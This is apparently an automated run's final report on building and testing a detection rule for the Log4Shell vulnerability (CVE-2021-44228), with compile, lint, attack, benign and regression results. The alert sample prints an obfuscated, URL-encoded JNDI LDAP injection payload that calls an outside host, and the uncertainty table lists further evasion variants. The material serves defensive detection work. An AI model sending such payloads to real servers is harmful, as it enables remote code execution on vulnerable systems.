# Final Report: CVE-2021-44228 (Log4Shell) Rule Generation

## Result: COMPLETE

**Rule**: `rules/230.log4shell_jndi_lookup.xml`
**Work dir**: `/tmp/mrg-eval3/B-log4shell/cache/mmt-rule-generator/20261116-121051`

## Evidence

### Compile & Lint
```bash
$S/test_rule.sh --rule rules/230.log4shell_jndi_lookup.xml --id 230 \
  --attack check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap \
  --benign check/pcap/http_1flow_p30.pcap --valgrind
```
- **PASS** compile — built with `-Werror`
- **PASS** lint — no chained comparisons
- **PASS** info — uses `http.uri`, `ip.src`, `ip.dst`
- **PASS** runtime — clean exit on both pcaps
- **PASS** attack — **1 alert** on `77.log4shel_ldap_uri_params_ev0_1request.pcap`
  - Sample: `10,0,"",1794831154,230,"detected","attack","Detect Log4Shell (CVE-2021-44228) JNDI Lookup Injection in HTTP URI"`
  - URI detected: `/test?q=%24%7B%24%7B%3A%3A-j%7D%24%7B%3A%3A-n%7D%24%7B%3A%3A-d%7D%24%7B%3A%3A-i%7D%3A%24%7B%3A%3A-l%7D%24%7B%3A%3A-d%7D%24%7B%3A%3A-a%7D%24%7B%3A%3A-p%7D%3A%2F%2F34.91.73.37%3A1389/...`
- **PASS** benign — **0 alerts** on `http_1flow_p30.pcap`
- **PASS** valgrind — no memory errors

### Regression
```bash
$S/regression.sh --out regression-after.txt
```
- 35/36 OK, 1 pre-existing FAIL (19.SQLI — unchanged from baseline)
- New check `77.log4shel_ldap_uri_params_ev0_1request`: **OK**

## Uncertainty

| Item | Detail |
|------|--------|
| Untested variants | Hex-encoded (`%3A%3A`), `${${lower:jndi}:...}` variants — not present in evidence pcap |
| Benign coverage | Only `http_1flow_p30.pcap` tested; other HTTP traffic patterns untested |
| Detection scope | Rule detects JNDI strings in HTTP URI only; does not cover `${jndi:` in other HTTP fields (headers, body) |

## Decision

No approval needed (unattended run). The rule compiles cleanly, detects the attack, produces zero false positives on the benign pcap, and passes regression. The rule is integrated into `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv`.
